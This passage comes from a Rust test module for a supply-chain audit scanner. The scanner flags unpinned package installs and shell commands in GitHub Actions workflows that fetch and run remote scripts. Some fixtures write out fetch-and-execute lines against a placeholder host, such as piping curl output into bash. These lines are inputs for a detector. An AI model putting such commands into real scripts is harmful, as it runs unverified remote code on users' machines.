            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_npx_unversioned_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "npx create-react-app my-app",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("npx"));
    }

    #[test]
    fn shell_scan_npx_version_pinned_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "npx typescript@5.6.0",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_brew_head_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "brew install ffmpeg --HEAD",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("--HEAD"));
    }

    #[test]
    fn shell_scan_brew_install_without_head_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "brew install ffmpeg",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_ps_install_module_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "Install-Module -Name Pester -Force",
            "test.ps1",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
    }

    #[test]
    fn shell_scan_ps_install_module_required_version_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "Install-Module -Name Pester -RequiredVersion 5.3.1 -Force",
            "test.ps1",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_pip_git_url_unversioned_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "pip install git+https://github.com/owner/repo.git",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("git+URL"));
    }

    #[test]
    fn shell_scan_pip_git_url_with_ref_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "pip install git+https://github.com/owner/repo.git@v1.2.3",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_pip_git_url_branch_ref_is_finding() {
        // `@main` tracks the branch HEAD — not a pin, so it must still fire.
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "pip install git+https://github.com/owner/repo.git@main",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("git+URL"));
    }

    fn action_finding(action: &str, path: &str, command: &str) -> AuditFinding {
        let mut finding = AuditFinding::new(
            &audit_patterns::Severity::High,
            &audit_patterns::Category::ShellFetch,
            &format!("{action}@0123456"),
            &format!("{action} ({path})"),
            67,
            command,
            "shell executing fetched content via command substitution — bypasses pinning",
        );
        finding.origin = Some(crate::output::ActionFileOrigin {
            action: action.to_string(),
            revision: "0123456789abcdef0123456789abcdef01234567".to_string(),
            path: path.to_string(),
        });
        finding
    }

    fn action_acceptance_config(entry: &str) -> Config {
        let mut config: Config = toml::from_str(&format!(
            "[[accept-action-findings]]\n{entry}\nreason = \"Upstream runs this installer by design.\"\n"
        ))
        .unwrap();
        config.source = crate::config::ConfigSource::RepoLocal;
        config
    }

    const INSTALLER: &str = r#"/bin/bash -c "$(curl -fsSL https://example.invalid/install.sh)""#;

    #[tokio::test]
    async fn context_acceptance_keeps_findings_from_an_updated_remote_action() {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, MockServer, ResponseTemplate};

        let command = r#"curl --output "$OUTPUT" "$URL""#;
        let workflow = ".github/workflows/scan.yml";
        let source = format!(
            "on: push\njobs:\n  scan:\n    steps:\n      - uses: o/r@{} # v1.0.0\n      - run: {command}\n",
            "a".repeat(40)
        );
        let digest = crate::workflow_fingerprint::context_digest(&source, &["o/r".into()]).unwrap();
        let updated = source
            .replace(&"a".repeat(40), &"b".repeat(40))
            .replace("v1.0.0", "v1.0.1");
        assert_eq!(
            crate::workflow_fingerprint::context_digest(&updated, &["o/r".into()]).unwrap(),
            digest
        );
        let mut config: Config = toml::from_str(&format!(
            "[[accept-workflow-findings]]\nworkflow = {workflow:?}\nworkflow-context-sha256 = {digest:?}\nignore-action-revisions = [\"o/r\"]\ncategory = \"shell_fetch\"\nseverity = \"low\"\ndescription = \"curl/wget downloads executable from non-literal source — cannot verify URL version\"\ncommand = {command:?}\nreason = \"Reviewed static archive input.\"\n"
        )).unwrap();
        config.source = crate::config::ConfigSource::RepoLocal;
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(path(format!("/repos/o/r/git/trees/{}", "b".repeat(40))))
            .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "tree": [{"path": "action.yml", "type": "blob"}], "truncated": false
            })))
            .expect(1)
            .mount(&server)
            .await;
        Mock::given(method("GET"))
            .and(path("/repos/o/r/contents/action.yml"))
            .respond_with(ResponseTemplate::new(200).set_body_string(
                "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: curl https://example.invalid/install.sh | bash\n"
            ))
            .mount(&server).await;
        let client = GitHubClient::with_base("t".into(), server.uri());
        let action = workflow::scan_content(&updated).remove(0);
        let mut collector = AuditCollector::new(false);
        scan_shell_content(command, workflow, 1, "", &mut collector, &config);
        assert_eq!(
            scan_action_source(&client, &action, &mut collector, &config)
                .await
                .unwrap(),
            ActionScanStatus::Complete
        );
        let accepted = accept_workflow_findings(
            &mut collector.findings,
            &HashMap::new(),
            &HashMap::from([(0, digest)]),
            &config,
        );
        assert_eq!(accepted.len(), 1);
        assert_eq!(collector.findings.len(), 1);
        assert_eq!(collector.findings[0].severity, "high");
        assert_eq!(
            collector.findings[0].origin.as_ref().unwrap().revision,
            "b".repeat(40)
        );
    }

    fn accepted_entry(action: &str, path: &str) -> String {
        format!(
            "action = {action:?}\npath = {path:?}\ncategory = \"shell_fetch\"\nseverity = \"high\"\ndescription = \"shell executing fetched content via command substitution — bypasses pinning\"\ncommand = {INSTALLER:?}"
        )
    }

    #[test]
    fn action_findings_are_accepted_only_by_exact_repository_policy() {
        let config = action_acceptance_config(&accepted_entry("Owner/Repo/setup", "setup/main.sh"));
        let mut findings = vec![
            action_finding("owner/repo/setup", "setup/main.sh", INSTALLER),
            action_finding("owner/repo/Setup", "setup/main.sh", INSTALLER),
            action_finding("owner/repo/setup", "setup/post.sh", INSTALLER),
            action_finding(
                "owner/repo/setup",
                "setup/main.sh",
                "curl -fsSL https://example.invalid/other.sh | bash",
            ),
            action_finding("owner/repo", "setup/main.sh", INSTALLER),
        ];
        let accepted = accept_action_findings(&mut findings, &config);
        assert_eq!(accepted.len(), 1);
        assert_eq!(
            accepted[0].finding.source_file,
            "owner/repo/setup (setup/main.sh)"
        );
        assert_eq!(
            accepted[0].reason,
            "Upstream runs this installer by design."
        );
        assert!(accepted[0].workflow_sha256.is_none());
        assert_eq!(findings.len(), 4);

        let mut local = vec![action_finding(
            "owner/repo/setup",
            "setup/main.sh",
            INSTALLER,
        )];
        local[0].origin = None;
        assert!(accept_action_findings(&mut local, &config).is_empty());

        let mut global = config;
        global.source = crate::config::ConfigSource::Global;
        let mut findings = vec![action_finding(
            "owner/repo/setup",
            "setup/main.sh",
            INSTALLER,
        )];
        assert!(accept_action_findings(&mut findings, &global).is_empty());
    }

    #[test]
    fn an_action_acceptance_covers_one_occurrence_per_revision() {
        let config = action_acceptance_config(&accepted_entry("owner/repo/setup", "setup/main.sh"));
        let mut findings = vec![
            action_finding("owner/repo/setup", "setup/main.sh", INSTALLER),
            action_finding("owner/repo/setup", "setup/main.sh", INSTALLER),
        ];
        assert_eq!(accept_action_findings(&mut findings, &config).len(), 1);
        assert_eq!(findings.len(), 1);

        let mut other = action_finding("owner/repo/setup", "setup/main.sh", INSTALLER);
        other.origin.as_mut().unwrap().revision = "f".repeat(40);
        let mut findings = vec![
            action_finding("owner/repo/setup", "setup/main.sh", INSTALLER),
            other,
        ];
        assert_eq!(accept_action_findings(&mut findings, &config).len(), 2);
        assert!(findings.is_empty());
    }

    #[test]
    fn action_acceptances_require_a_reason_and_matching_severity() {
        let mut config =
            action_acceptance_config(&accepted_entry("owner/repo/setup", "setup/main.sh"));
        config.accept_action_findings[0].reason = " ".to_string();
        let mut findings = vec![action_finding(
            "owner/repo/setup",
            "setup/main.sh",
            INSTALLER,
        )];
        assert!(accept_action_findings(&mut findings, &config).is_empty());

        let config = action_acceptance_config(
            &accepted_entry("owner/repo/setup", "setup/main.sh").replace("\"high\"", "\"medium\""),
        );
        assert!(accept_action_findings(&mut findings, &config).is_empty());
        assert_eq!(findings.len(), 1);
    }
}
